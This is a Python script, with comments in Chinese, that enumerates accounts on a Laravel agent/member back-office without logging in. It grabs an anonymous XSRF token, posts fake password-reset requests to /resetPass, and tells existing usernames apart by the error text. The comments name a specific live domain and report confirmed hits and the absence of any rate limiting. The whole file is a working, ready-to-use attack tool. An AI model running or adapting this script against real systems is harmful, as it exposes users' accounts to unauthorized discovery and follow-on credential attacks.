#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# Laravel 代理/会员后台 POST /resetPass 完全免登录账号存在性枚举
# 用法: python resetpass_enum.py <base_url> users.txt
# 判据: "验证失败"(含"验证失败，请重试") -> EXISTS ; "用户名错误" -> NOT_EXIST
# 前置: 无需任何账号；先匿名 GET / 拿 XSRF-TOKEN（cookie 值需 urldecode 后放进 X-XSRF-TOKEN 头）
# 实测: dl.yz8801.com task#4 / finding 40；11 真实账号全 EXISTS，6 假账号全 NOT_EXIST；100 连发无 429/无锁定
import sys, time, urllib.parse, requests, urllib3
urllib3.disable_warnings()

BASE = sys.argv[1].rstrip('/') if len(sys.argv) > 1 else 'https://dl.example.com'
USERFILE = sys.argv[2] if len(sys.argv) > 2 else 'users.txt'
RATE = 1.0

UA = 'Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 Chrome/131.0 Mobile Safari/537.36'

s = requests.Session()
s.headers.update({'User-Agent': UA, 'Accept': 'application/json, text/plain, */*'})
s.verify = False

# 1) 匿名 GET 建立会话并取 Laravel 双提交 CSRF token
s.get(BASE + '/', timeout=20)
xsrf = urllib.parse.unquote(s.cookies.get('XSRF-TOKEN', '')) if 'XSRF-TOKEN' in s.cookies else None
if xsrf:
    s.headers['X-XSRF-TOKEN'] = xsrf
print('[i] cookies: %s  xsrf: %s' % (','.join(c.name for c in s.cookies), (xsrf or 'NONE')[:12] + '...'))


def probe(username):
    # 注意: password/password_new 用临时值，避免万一被改密
    data = {'username': username, 'password': 'Abc12345',
            'password_new': 'Abc12345', 'verify': '123456'}
    try:
        r = s.post(BASE + '/resetPass', data=data, timeout=20)
        msg = str(r.json().get('message', ''))
    except Exception as e:
        return 'ERROR', str(e)[:80]
    if '验证失败' in msg:      # 验证失败，请重试  => 已过账号校验
        return 'EXISTS', msg
    if '用户名错误' in msg:     # 用户名错误          => 账号不存在
        return 'NOT_EXIST', msg
    return 'UNKNOWN', msg[:120]


if __name__ == '__main__':
    users = [x.strip() for x in open(USERFILE, encoding='utf-8')
             if x.strip() and not x.startswith('#')]
    hits = []
    for u in users:
        tag, msg = probe(u)
        if tag == 'EXISTS':
            hits.append(u)
        print('%-24s %-10s %s' % (u, tag, msg))
        time.sleep(RATE)
    print('\n[+] EXISTS (%d): %s' % (len(hits), ','.join(hits)))